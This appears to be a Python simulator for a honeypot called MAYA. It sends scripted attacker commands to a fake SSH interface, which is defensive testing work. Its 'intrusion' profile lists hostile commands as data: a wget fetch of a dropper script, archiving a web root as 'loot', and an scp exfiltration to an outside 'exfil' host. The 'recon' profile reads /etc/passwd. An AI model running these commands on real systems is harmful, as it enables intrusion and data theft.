#!/usr/bin/env python3
"""
MAYA attack simulator.

Connects to the fake SSH interaction layer and runs scripted attacker commands.
No payloads are executed locally; this only emits text commands.
"""

from __future__ import annotations

import argparse
import socket
import time
from dataclasses import dataclass


PROMPT = b"maya@dmz:~$ "


@dataclass
class AttackProfile:
    name: str
    commands: list[str]
    delay_seconds: float = 0.7


PROFILES: dict[str, AttackProfile] = {
    "recon": AttackProfile(
        name="recon",
        commands=[
            "whoami",
            "uname -a",
            "pwd",
            "ls -la",
            "cat /etc/passwd",
            "id",
        ],
    ),
    "intrusion": AttackProfile(
        name="intrusion",
        commands=[
            "whoami",
            "ls",
            "wget http://172.16.10.3/dropper.sh",
            "sudo -l",
            "ssh admin@10.10.24.9",
            "tar -czf loot.tar.gz /var/www/html",
            "scp loot.tar.gz exfil@10.10.31.6:/tmp",
        ],
    ),
}


def recv_until_prompt(sock: socket.socket, timeout: float = 4.0) -> str:
    sock.settimeout(timeout)
    data = bytearray()
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data.extend(chunk)
        if PROMPT in data:
            break
    return data.decode("utf-8", errors="ignore")


def run_profile(host: str, port: int, profile: AttackProfile) -> None:
    with socket.create_connection((host, port), timeout=4.0) as sock:
        banner = recv_until_prompt(sock)
        print("[sim] connected")
        print(banner.strip())

        for command in profile.commands:
            print(f"[sim] > {command}")
            sock.sendall(command.encode("utf-8") + b"\n")
            output = recv_until_prompt(sock)
            # Strip trailing prompt for cleaner output.
            output = output.replace(PROMPT.decode(), "").strip()
            print(output)
            time.sleep(profile.delay_seconds)

        sock.sendall(b"exit\n")
        final = sock.recv(4096).decode("utf-8", errors="ignore").strip()
        if final:
            print(final)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Run MAYA attack simulation profile")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", default=2222, type=int)
    parser.add_argument("--profile", choices=sorted(PROFILES.keys()), default="recon")
    args = parser.parse_args()

    selected = PROFILES[args.profile]
    run_profile(args.host, args.port, selected)
